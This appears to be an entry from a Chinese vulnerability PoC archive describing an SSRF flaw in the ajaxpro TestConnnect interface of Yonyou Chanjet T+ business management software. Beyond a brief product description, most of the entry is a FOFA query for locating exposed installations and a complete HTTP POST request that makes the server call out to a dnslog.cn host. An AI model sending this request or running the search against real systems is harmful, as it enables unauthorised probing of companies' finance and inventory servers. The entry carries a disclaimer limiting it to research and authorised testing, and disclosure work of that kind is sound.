---
title: 用友畅捷通-TPlus系统接口ajaxpro存在ssrf漏洞
cve: ''
severity: 中危
type: SSRF
vendor: 用友
product: 畅捷通T+
published: '2024-08-01'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-7735.html
biupoc_url: https://poc.biu.life/ti/VzVzYS_Yfn2p08plo5vok7I-FwBzUNEuBA_7NmyPSUlrBeJlyT7bhfeLMeN7DF4lL9YHsxs0udFv0agw3bAzaaEETJpWNuXTt2dO3zfnaYqXSlA
references: []
---

# 用友畅捷通-TPlus系统接口ajaxpro存在ssrf漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/VzVzYS_Yfn2p08plo5vok7I-FwBzUNEuBA_7NmyPSUlrBeJlyT7bhfeLMeN7DF4lL9YHsxs0udFv0agw3bAzaaEETJpWNuXTt2dO3zfnaYqXSlA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：SSRF
- **影响产品**：畅捷通T+
- **收录日期**：2024-08-01
- **PoC 状态**：Public

## 描述

畅捷通 T+是一款基于互联网的新型企业管理软件，功能模块包括：财务管理、采购管理、库存管理等。主要针对中小型工贸和商贸企业的财务业务一体化应用，融入了社交化、移动化、物联网、电子商务、互联网信息订阅等元素。用友畅捷通-TPlus系统接口ajaxpro存在ssrf漏洞

## PoC

```http
# 用友畅捷通-TPlus系统接口ajaxpro存在ssrf漏洞







## fofa



```yaml

app="畅捷通-TPlus"

```



## poc



```yaml

POST /tplus/ajaxpro/Ufida.T.SM.UIP.UA.AddressSettingController,Ufida.T.SM.UIP.ashx?method=TestConnnect HTTP/1.1

Host:

User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:128.0) Gecko/20100101 Firefox/128.0

Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/png,image/svg+xml,*/*;q=0.8

Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2

Accept-Encoding: gzip, deflate

Connection: close

Cookie: ASP.NET_SessionId=sfzg0pgxvld3ltgimecqkjg4; Hm_lvt_fd4ca40261bc424e2d120b806d985a14=1721822405; Hm_lpvt_fd4ca40261bc424e2d120b806d985a14=1721822415; HMACCOUNT=AFE08148BD092161

Upgrade-Insecure-Requests: 1

Priority: u=0, i

Content-Type: application/x-www-form-urlencoded

Content-Length: 36



{

  "address":"ftlhbc.dnslog.cn"

}

```
```

独立文件：[`pocs/2024/2024_用友畅捷通-tplus系统接口ajaxpro存在ssrf漏洞.http`](../../pocs/2024/2024_用友畅捷通-tplus系统接口ajaxpro存在ssrf漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2024-7735.html
- 无
